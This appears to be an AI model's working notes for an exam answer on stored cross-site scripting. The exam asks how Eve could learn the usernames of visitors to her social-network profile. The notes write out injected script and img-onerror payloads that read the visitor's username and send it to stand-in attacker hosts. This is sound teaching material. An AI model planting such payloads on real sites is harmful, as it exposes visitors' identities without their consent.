We need answer exam. Need understand XSS. Need provide answer to A only? Topic has question A. Need write complete answer to A.md. Need rigorous. Need consider friendly.com social network, HTML in about me, displayed to viewers. User cannot know who visited profile. Logged in username displayed corner of page. Logout button leads to friendly.com/logout logs out. Eve wants discover usernames of users visiting her profile. She can include HTML content in about me. Likely XSS: inject script that reads displayed username (DOM) when logged-in visitor views profile, exfiltrates to Eve. Also can use CSRF? Need privacy violation. Need mention same-origin? The profile page on friendly.com, script executes in friendly.com origin, can access DOM where username displayed at corner. It can send to attacker via image/request. Need account for how to identify? Eve's malicious profile about me rendered to visitors. If visitor logged in, page displays their username corner. Injected script reads it. If not logged in maybe no username. Need exfiltrate. Need perhaps logout button? Context includes logout button maybe relevant to another part? Question A only 2 points. Need answer exact.

Need think if there are subtleties: The username displayed "for him at the corner of the page" means only visible to logged-in user? The attacker's script runs as page's origin, can read DOM. If the username is rendered server-side in HTML, script can parse it or document.body. If dynamically set, MutationObserver or setTimeout. Then exfiltrate by creating Image().src = "https://eve.example/collect?u="+encodeURIComponent(username). Since no CORS needed for image. CSP? Not stated. HTML injection allowed. Stored XSS in about me. It affects every visitor. Need mention if HTML content sanitized? It says can include HTML content. For XSS need script execution or event handlers. If only HTML not script? "include HTML content" maybe could include `<script>` or `<img onerror>`? Need state assuming script/event handler allowed; if only harmless tags maybe not. But topic XSS, yes.

Could also discover via CSS? Since HTML content could include `<img src="/logout">`? Wait context "logout button leads to /logout logs user out" maybe for CSRF? But question A privacy violation could use forced logout? How does logout help? Maybe to detect if user is logged in? Hmm.

Let's parse full problem context. It introduces:
- A user cannot know who visited his profile.
- When a user logs in, his username is displayed for him at corner of page.
- logout button leads to friendly.com/logout which logs user out.
Eve discovered she can include HTML content in about me section displayed to users viewing profile.

Question A: Privacy Violation (2 points) How can Eve discover usernames of users visiting her profile?

Potential approaches:
1. Stored XSS reads username displayed and sends to Eve.
2. Maybe use CSRF with logout? To determine whether visitor is logged in? But not username. Could redirect to logout and then inspect? Not.
3. Maybe inject `<img src="/logout">`? When visitor visits, it logs them out. But not username. Context about logout could be red herring or for part B? The problem only shows A? Maybe there are omitted parts? It says topic XSS (7 points), then Question A (2 points). We only need A. The context includes logout maybe for other question(s) not shown? Actually maybe the exam asks only A? The prompt includes "Question A: Privacy Violation (2 points)" and no B. They included logout perhaps from full context where there is B about CSRF? But we answer A. Need maybe mention logout button not necessary.

Need write rigorous reasoning. Since answer saved as A.md. Should be Markdown. Need perhaps include code snippet. Need explain origin and exfiltration. Need mention username is per-user secret? It is displayed for logged-in user. Since script on same page, same origin, can read it. Need mention no need to know who visited before; the script leaks.

Potential issue: If Eve injects into her about me, when someone views profile, the page contains other user's username in header. Script can access it. But if script is stored in about me and displayed to all, it executes in context of friendly.com. It can read `document.body.innerText` or specific selector. Then sends request to Eve's server. The request includes username. Eve sees in server logs. This violates privacy because visitor didn't intend to reveal identity. The server can also set cookies? But not needed.

Need mention "username displayed for him at corner" means attacker can read text content. If username is in an element with id, use that. If not, use DOM traversal. Need maybe mention script can get it from page itself even if not accessible via API. Example:

<img src=x onerror="fetch('https://evil.example/collect?u='+encodeURIComponent(document.querySelector('#username').innerText))">

or

<script>
new Image().src = 'https://attacker.example/collect?u=' + encodeURIComponent(document.getElementById('username').innerText);
</script>

If CSP blocks inline, use `<img onerror>`, but not stated. Need not overcomplicate.

Need mention alternative if only HTML allowed but no JavaScript: CSS-based exfiltration? The problem says XSS, so likely script. But "include HTML content" maybe not script? XSS via HTML injection includes event handlers. Need state "assuming the about-me field is vulnerable to stored XSS, as the question implies; if scripts/event handlers are stripped, this exact attack is mitigated." Could mention if only raw HTML but not JS, no direct read due to same-origin? Actually CSS can exfiltrate attribute values with selectors but username text cannot be selected by CSS. If username in value attribute, CSS attribute selectors can leak; but text not. Since question XSS, okay.

Need perhaps discuss how to scale: Every visitor triggers request; Eve's server logs IP/time/referrer plus username. She can correlate. The username parameter reveals visitor. If multiple, each request. Need mention if user is not logged in, no username; script can ignore missing element. If logged in, username exists.

Need consider if "username is displayed for him at corner of page" but maybe not in profile page? It says when user logs in, his username displayed for him at corner of page. Likely all pages. So viewing profile shows username. If not, script could navigate? Hmm. We assume.

Need include "friendly.com/logout" context? Could be used to force logout after exfiltration? Not necessary. But maybe there is a clever CSRF trick: Since user cannot know who visited, Eve could inject HTML that causes visitors to log out. Then when they try to log in, maybe username appears? No.

Could use login CSRF? If Eve can include HTML, she can include an iframe to friendly.com/logout? But not discover username. The logout button might be relevant to another question: "How can Eve log out visitors" via CSRF. The context about logout might be for question B omitted. The prompt includes only A? It says "Topic: Cross Site Scripting (XSS) (7 points)" but only A 2 points. Maybe the question is part of larger exam; they only ask A. The logout context may be extraneous or for later. We should not include B. Answer only A.

Need format: Markdown. Should be complete answer. Could start "Eve can use stored XSS..." and code. Need ensure no tools mention. The final answer should be exact content of A.md. Since they ask "Write your complete answer to /app/answers/A.md in Markdown". Our reply is saved as file. Need output Markdown only, no extra explanation. Use rigorous reasoning.

Need maybe include "The injected content executes with friendly.com origin, so the same-origin policy does not stop it from reading the DOM; it only stops reading other origins. Exfiltration to Eve's origin is allowed because image/`fetch` can send requests (no CORS needed for no-cors image)."

Need mention "Eve's server must be controlled by Eve, e.g. attacker.example." The exfil request is cross-origin but allowed as a GET; CORS not required if using image. If using fetch with no-cors, response opaque. But she only needs request. Could include `<img src="https://eve.example/log?u=...">`.

Potential problem: The script may be blocked by CSP or sanitization. Not stated; problem says vulnerability exists. We can state "provided the field permits executable HTML/JS (as implied by XSS)". Good.

Need maybe mention "username displayed at corner" could be obtained via `document.cookie`? No, username not cookie maybe. But DOM is enough. If username is in server-rendered HTML, script can read. If it's loaded after script, use `window.onload` or `MutationObserver`/`setTimeout`.

Need maybe mention "If there are multiple frames" no.

Let's craft final answer:

```
Eve stores a malicious payload in her "about me" field. When a logged-in user visits Eve's profile, the payload runs as part of friendly.com. The page already contains the visitor's username in the corner (e.g. element #current-user). The payload reads that text and sends it to Eve's server:

<script>
  addEventListener('load', function () {
    var u = document.querySelector('#current-user').textContent.trim();
    if (u) new Image().src = 'https://eve.example/collect?u=' + encodeURIComponent(u);
  });
</script>
```

or event handler:

```
<img src=x onerror="new Image().src='https://eve.example/collect?u='+encodeURIComponent(document.querySelector('#current-user').innerText)">
```

Then Eve's server logs `u`. Since script is same-origin with friendly.com, it can read the DOM; exfil request is an ordinary cross-origin GET. If username inserted dynamically, use DOMContentLoaded/MutationObserver. If not logged in, no username / empty, request can be skipped. This leaks identities of all logged-in visitors who view her profile, defeating "cannot know who visited". Need mention Eve can also see IP/referrer but username is key. This is stored XSS privacy violation.

Need maybe include "The logout button is irrelevant; no need to log them out." Could mention "No CSRF/logout is needed." But maybe not.

Need final answer only.